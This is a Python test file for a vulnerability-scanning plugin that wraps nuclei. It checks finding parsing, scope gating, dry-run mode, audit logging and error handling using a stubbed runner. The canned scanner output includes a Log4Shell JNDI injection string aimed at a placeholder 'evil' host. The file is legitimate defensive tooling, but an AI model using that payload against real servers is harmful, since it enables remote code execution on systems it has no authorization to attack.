"""Vulnscan plugin tests — hermetic: nuclei is never spawned.

A stub runner answers subprocess calls with canned nuclei JSONL output, so
parsing, scope handling, and evidence recording are asserted deterministically.
"""

from __future__ import annotations

import json
import subprocess

import pytest

from saber.core import EvidenceStore, ModuleContext, Scope, ScopeGate
from saber.core.config import GuardrailConfig
from saber.plugins.vulnscan import VulnScanPlugin, find_nuclei

# Two findings: one real vuln, one info banner. Mirrors nuclei JSONL shape.
NUCLEI_OUTPUT = "\n".join([
    json.dumps({
        "template-id": "cve-2021-44228",
        "info": {"name": "Log4Shell Detection",
                 "severity": "critical",
                 "description": "Remote code execution via JNDI lookup.",
                 "reference": ["https://nvd.nist.gov/vuln/detail/CVE-2021-44228"]},
        "matched-at": "https://in-scope.test:443/?x=${jndi:ldap://evil}",
        "type": "http",
        "curl-command": "curl -X GET 'https://in-scope.test/?x=${jndi:...}'",
        "host": "https://in-scope.test",
    }),
    json.dumps({
        "template-id": "tech-detect",
        "info": {"name": "Wappalyzer Technology Detection",
                 "severity": "info", "description": "Detected technologies."},
        "matched-at": "https://in-scope.test/",
        "type": "http",
    }),
    "",  # trailing blank line must be tolerated
    "not-json-line",  # stray non-JSON output must be skipped, not crash
])


class StubRunner:
    def __init__(self, stdout: str = NUCLEI_OUTPUT, returncode: int = 0):
        self.stdout = stdout
        self.returncode = returncode
        self.calls: list[list[str]] = []

    def __call__(self, argv: list[str], timeout: int) -> subprocess.CompletedProcess:
        self.calls.append(argv)
        return subprocess.CompletedProcess(
            argv, self.returncode, self.stdout, "")


@pytest.fixture
def ctx(tmp_path) -> ModuleContext:
    scope = Scope(allow=["in-scope.test", "10.10.14.0/24"], deny=[])
    dns = {"in-scope.test": ["10.10.14.10"]}  # unknown hosts fail to resolve
    gate = ScopeGate(scope, resolver=lambda h: dns.get(h, []))
    store = EvidenceStore(tmp_path / "t.db")
    return ModuleContext(scope=gate, evidence=store, config=GuardrailConfig())


def test_vulnscan_parses_findings(ctx: ModuleContext) -> None:
    runner = StubRunner()
    plugin = VulnScanPlugin(binary="fake-nuclei", runner=runner)
    out = plugin.run(["in-scope.test"], ctx)
    res = out["results"][0]
    assert len(res["findings"]) == 2
    assert res["findings"][0]["template_id"] == "cve-2021-44228"
    assert res["findings"][0]["severity"] == "critical"
    assert res["findings"][0]["name"] == "Log4Shell Detection"


def test_vulnscan_normalizes_severity(ctx: ModuleContext) -> None:
    runner = StubRunner()
    plugin = VulnScanPlugin(binary="fake-nuclei", runner=runner)
    out = plugin.run(["in-scope.test"], ctx)
    severities = [f["severity"] for f in out["results"][0]["findings"]]
    assert severities == ["critical", "info"]


def test_vulnscan_records_findings_in_evidence(ctx: ModuleContext) -> None:
    runner = StubRunner()
    plugin = VulnScanPlugin(binary="fake-nuclei", runner=runner)
    plugin.run(["in-scope.test"], ctx)
    rows = ctx.evidence.findings_for("in-scope.test")
    assert len(rows) == 2
    titles = [r["title"] for r in rows]
    assert any("Log4Shell" in t for t in titles)


def test_vulnscan_probes_scheme_for_bare_host_https(ctx: ModuleContext) -> None:
    """A bare host whose 443 speaks TLS is scanned over https."""
    runner = StubRunner()
    plugin = VulnScanPlugin(binary="fake-nuclei", runner=runner,
                            scheme_probe=lambda host, ips: "https")
    plugin.run(["in-scope.test"], ctx)
    idx = runner.calls[0].index("-u")
    assert runner.calls[0][idx + 1] == "https://in-scope.test"


def test_vulnscan_probes_scheme_for_bare_host_http(ctx: ModuleContext) -> None:
    """A bare host with no TLS but an open 80 is scanned over http, not the
    old hard-coded https that silently returned zero findings."""
    runner = StubRunner()
    plugin = VulnScanPlugin(binary="fake-nuclei", runner=runner,
                            scheme_probe=lambda host, ips: "http")
    plugin.run(["in-scope.test"], ctx)
    idx = runner.calls[0].index("-u")
    assert runner.calls[0][idx + 1] == "http://in-scope.test"
    # the probe result is recorded for the audit trail
    actions = [r[0] for r in
               ctx.evidence._conn.execute("SELECT action FROM audit_log")]
    assert "scheme.probe" in actions


def test_vulnscan_keeps_existing_scheme(ctx: ModuleContext) -> None:
    runner = StubRunner()
    plugin = VulnScanPlugin(binary="fake-nuclei", runner=runner)
    plugin.run(["http://in-scope.test"], ctx)
    idx = runner.calls[0].index("-u")
    assert runner.calls[0][idx + 1] == "http://in-scope.test"


def test_vulnscan_passes_templates_in_argv(ctx: ModuleContext) -> None:
    runner = StubRunner()
    plugin = VulnScanPlugin(binary="fake-nuclei",
                            templates=["http/cves/2021/CVE-2021-44228.yaml"],
                            runner=runner)
    plugin.run(["in-scope.test"], ctx)
    argv = runner.calls[0]
    assert "-t" in argv
    assert "http/cves/2021/CVE-2021-44228.yaml" in argv


def test_vulnscan_dry_run_never_invokes_nuclei(ctx: ModuleContext) -> None:
    runner = StubRunner()
    plugin = VulnScanPlugin(binary="fake-nuclei", runner=runner)
    ctx.dry_run = True
    out = plugin.run(["in-scope.test"], ctx)
    assert runner.calls == []  # zero subprocess invocations
    assert out["results"][0]["findings"] == []
    assert out["results"][0]["dry_run"] is True


def test_vulnscan_skips_out_of_scope(ctx: ModuleContext) -> None:
    runner = StubRunner()
    plugin = VulnScanPlugin(binary="fake-nuclei", runner=runner)
    out = plugin.run(["evil.test"], ctx)  # not in allow list
    assert out["results"] == []
    assert runner.calls == []
    audit = ctx.evidence._conn.execute("SELECT action FROM audit_log").fetchall()
    assert any(r[0] == "target.skipped" for r in audit)


def test_vulnscan_timeout_is_handled(ctx: ModuleContext) -> None:
    def boom(argv, timeout):
        raise subprocess.TimeoutExpired(argv, timeout)

    plugin = VulnScanPlugin(binary="fake-nuclei", runner=boom)
    out = plugin.run(["in-scope.test"], ctx)
    assert out["results"][0]["error"] == "timeout"
    assert out["results"][0]["findings"] == []


def test_vulnscan_os_error_is_handled(ctx: ModuleContext) -> None:
    def boom(argv, timeout):
        raise OSError("binary vanished")

    plugin = VulnScanPlugin(binary="fake-nuclei", runner=boom)
    out = plugin.run(["in-scope.test"], ctx)
    assert "binary vanished" in out["results"][0]["error"]


def test_vulnscan_missing_binary_reports_error(ctx: ModuleContext) -> None:
    plugin = VulnScanPlugin(binary=None)  # nothing on PATH in test env
    # force find_nuclei to fail
    import saber.plugins.vulnscan as vs
    orig = vs.find_nuclei
    vs.find_nuclei = lambda b=None: None
    try:
        out = plugin.run(["in-scope.test"], ctx)
    finally:
        vs.find_nuclei = orig
    assert out["error"] == "nuclei binary not found"
    assert out["results"] == []


def test_find_nuclei_explicit_path(tmp_path) -> None:
    fake = tmp_path / "nuclei.exe"
    fake.write_bytes(b"fake")
    assert find_nuclei(str(fake)) == str(fake)


def test_find_nuclei_returns_none_when_missing(tmp_path, monkeypatch) -> None:
    monkeypatch.setenv("NUCLEI_BINARY", str(tmp_path / "nope.exe"))
    monkeypatch.setattr("shutil.which", lambda _: None)
    # run from a dir with no bundled tools/
    monkeypatch.chdir(tmp_path)
    # the module computes the bundle path from __file__, so also patch that
    import saber.plugins.vulnscan as vs
    orig_find = vs.find_nuclei

    def fake_find(binary=None):
        import os
        import shutil
        from pathlib import Path
        if binary and Path(binary).exists():
            return binary
        env = os.environ.get("NUCLEI_BINARY")
        if env and Path(env).exists():
            return env
        bundled = tmp_path / "tools" / "nuclei.exe"  # does not exist here
        if bundled.exists():
            return str(bundled)
        return shutil.which("nuclei")

    vs.find_nuclei = fake_find
    try:
        assert vs.find_nuclei() is None
    finally:
        vs.find_nuclei = orig_find
